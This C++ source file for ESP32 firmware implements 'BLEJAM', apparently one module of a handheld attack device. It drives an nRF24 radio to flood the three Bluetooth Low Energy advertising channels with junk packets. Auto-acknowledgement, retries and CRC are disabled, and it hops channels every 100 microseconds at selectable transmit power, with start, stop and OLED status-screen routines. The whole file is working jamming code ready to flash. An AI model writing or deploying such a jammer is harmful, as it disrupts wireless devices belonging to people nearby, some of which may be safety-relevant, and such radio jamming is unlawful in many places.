#include "attacks/blejam.h"

#include "utils/display.h"
#include "utils/radio.h"
#include <RF24.h>
#include <WiFi.h>
#include <esp32-hal-bt.h>
#include <cstring>

namespace
{
    constexpr rf24_pa_dbm_e POWER_LEVELS[] = {
        RF24_PA_MIN, RF24_PA_LOW, RF24_PA_HIGH, RF24_PA_MAX};
    constexpr const char *POWER_NAMES[] = {"MIN", "LOW", "HIGH", "MAX"};
    constexpr int POWER_LEVEL_COUNT = sizeof(POWER_LEVELS) / sizeof(POWER_LEVELS[0]);

    int selectedPower = 1; // Start at LOW
    bool radio1Connected = false;
    bool radioConnected = false;
    bool blejamActive = false;
    wifi_mode_t previousWifiMode = WIFI_MODE_NULL;
    bool previousBluetoothRunning = false;

    // BLE advertising channels map to nRF24 channel numbers 2, 26, and 80.
    constexpr uint8_t BLE_ADV_CHANNELS[] = {2, 26, 80};
    constexpr uint8_t BLE_ADV_CHANNEL_COUNT = sizeof(BLE_ADV_CHANNELS) / sizeof(BLE_ADV_CHANNELS[0]);
    constexpr uint32_t HOP_INTERVAL_US = 100;
    uint8_t junk[32];
    uint8_t channelIndex = 0;

    void apply_power()
    {
        if (radioConnected)
            radio2.setPALevel(POWER_LEVELS[selectedPower]);
    }

    void draw_power_screen()
    {
        display.clearDisplay();
        display.setTextSize(1);
        display.setTextColor(SH110X_WHITE);
        display.setCursor(3, 3);
        display.print(F("BLEJAM"));
        display.setCursor(96, 3);
        display.print(F("POWER"));
        display.drawFastHLine(0, 13, SCREEN_WIDTH, SH110X_WHITE);

        display.setCursor(8, 17);
        display.print(F("R1:"));
        display.print(radio1Connected ? F("OK") : F("FAIL"));
        display.setCursor(72, 17);
        display.print(F("R2:"));
        display.print(radioConnected ? F("OK") : F("FAIL"));

        display.drawRoundRect(8, 29, 112, 23, 3, SH110X_WHITE);
        display.setTextSize(2);
        if (radioConnected)
        {
            display.setCursor(43, 32);
            display.print(POWER_NAMES[selectedPower]);
        }
        else
        {
            display.setCursor(34, 32);
            display.print(F("NO R2"));
        }

        display.setTextSize(1);
        display.drawFastHLine(0, 54, SCREEN_WIDTH, SH110X_WHITE);
        display.setCursor(4, 57);
        display.print(F("UP/DN change OK back"));
        display.display();
    }

    static void configure_rf(RF24 &radio, uint8_t channel)
    {
        radio.setAutoAck(false);
        radio.stopListening();
        radio.setRetries(0, 0);
        radio.setPALevel(POWER_LEVELS[selectedPower], true);
        radio.setDataRate(RF24_2MBPS);
        radio.setCRCLength(RF24_CRC_DISABLED);
        radio.setChannel(channel);
    }

}

void init_blejam()
{
    selectedPower = 1;
    radio1Connected = init_radio1();
    radioConnected = init_radio();
    channelIndex = 0;

    Serial.print("BLEJAM init: R1=");
    Serial.print(radio1Connected ? "OK" : "FAIL");
    Serial.print(" R2=");
    Serial.println(radioConnected ? "OK" : "FAIL");

    draw_power_screen();
}

void change_blejam_power(int direction)
{
    if (direction > 0)
        selectedPower = (selectedPower + 1) % POWER_LEVEL_COUNT;
    else if (direction < 0)
        selectedPower = (selectedPower + POWER_LEVEL_COUNT - 1) % POWER_LEVEL_COUNT;

    apply_power();

    if (blejamActive && radioConnected)
        radio2.setPALevel(POWER_LEVELS[selectedPower], true);

    draw_power_screen();
}

void start_blejam()
{
    if (blejamActive)
        return;

    if (!radioConnected)
    {
        Serial.println("BLEJAM not started: no nRF24 radio detected");
        draw_power_screen();
        return;
    }

    previousWifiMode = WiFi.getMode();
    previousBluetoothRunning = btStarted();

    if (previousWifiMode != WIFI_MODE_NULL)
        WiFi.mode(WIFI_MODE_NULL);
    if (previousBluetoothRunning)
        btStop();

    radio2.powerUp();
    configure_rf(radio2, BLE_ADV_CHANNELS[channelIndex]);
    std::memset(junk, 0xAA, sizeof(junk));
    radio2.setPayloadSize(sizeof(junk));
    Serial.println("R2 advertising-channel packet flooding started");

    blejamActive = true;
}

void perform_blejam()
{
    if (!blejamActive)
        return;

    static uint32_t lastHop = 0;
    const uint32_t now = micros();
    if (now - lastHop < HOP_INTERVAL_US)
        return;
    lastHop = now;

    if (radioConnected)
    {
        radio2.setChannel(BLE_ADV_CHANNELS[channelIndex]);
        radio2.write(junk, sizeof(junk));
        channelIndex = (channelIndex + 1) % BLE_ADV_CHANNEL_COUNT;
    }
}

void stop_blejam()
{
    if (!blejamActive)
        return;

    if (radioConnected)
        radio2.powerDown();

    if (previousWifiMode != WIFI_MODE_NULL)
        WiFi.mode(previousWifiMode);
    if (previousBluetoothRunning)
        btStart();

    blejamActive = false;
    Serial.println("BLEJAM stopped");
    draw_power_screen();
}
